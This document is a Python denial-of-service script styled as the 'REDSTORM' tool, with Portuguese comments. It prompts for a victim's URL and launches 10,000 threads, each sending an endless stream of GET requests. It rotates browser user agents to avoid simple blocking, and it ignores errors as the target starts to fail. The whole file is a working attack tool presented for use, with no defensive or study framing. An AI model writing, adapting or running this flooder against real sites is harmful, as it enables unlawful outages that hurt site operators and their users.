import threading
import requests
import random
import sys
import time

VERMELHO = "\033[31m"
VERDE = "\033[92m"
AMARELO = "\033[33m"
ROJO = "\033[91m"
RESET = "\033[0m"

progress_chars = [
    "=" * i + " " * (20 - i) 
    for i in range(21)
]

for i, progress in enumerate(progress_chars):
    porcento = int((i + 1) / len(progress_chars) * 100)
    sys.stdout.write(
        "\r" + VERMELHO + progress + f" {porcento}%"
    )
    sys.stdout.flush()
    time.sleep(0.1)

print(RESET)

#menu

print(ROJO + """╔══════════════════════════════╗
║          REDSTORM            ║
║       CYBER WANDERER         ║
╚══════════════════════════════╝""" + RESET)
print(ROJO + "GitHub: https://github.com/kennedy-0" + RESET)
# Configurações do Alvo
TARGET_URL = str(input(ROJO + "Digite a URL do alvo: " + RESET))  # Substitua pela URL da vítima
THREADS_COUNT = 10000               # Quantidade de threads simultâneas
REQUEST_COUNT = 1000000             # Requisições por thread

# Lista de User-Agents para evitar bloqueios simples por assinatura de navegador
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0"
]

def attack():
    """Função que executa o loop de requisições"""
    while True:
        try:
            # Seleciona um User-Agent aleatório para cada requisição
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Cache-Control': 'no-cache',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive'
            }
            # Dispara a requisição GET
            # O timeout curto evita que a thread fique travada esperando o servidor lento
            response = requests.get(TARGET_URL, headers=headers, timeout=5)
            
            # Opcional: imprimir status para monitoramento
            # print(f"Request sent: {response.status_code}")
            
        except requests.exceptions.RequestException:
            # Ignora erros de conexão (comum quando o servidor começa a cair)
            pass

def start_attack():
    print(f"Iniciando ataque em: {TARGET_URL}")
    print(f"Lançando {THREADS_COUNT} threads...")
    
    threads = []
    
    for i in range(THREADS_COUNT):
        t = threading.Thread(target=attack)
        t.daemon = True # Garante que as threads fechem ao encerrar o script principal
        threads.append(t)
        t.start()
        
    print("Ataque em execução. Pressione Ctrl+C para parar.")
    
    # Mantém o script principal vivo enquanto as threads rodam
    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("\nAtaque interrompido pelo usuário.")
        sys.exit()

if __name__ == "__main__":
    start_attack()
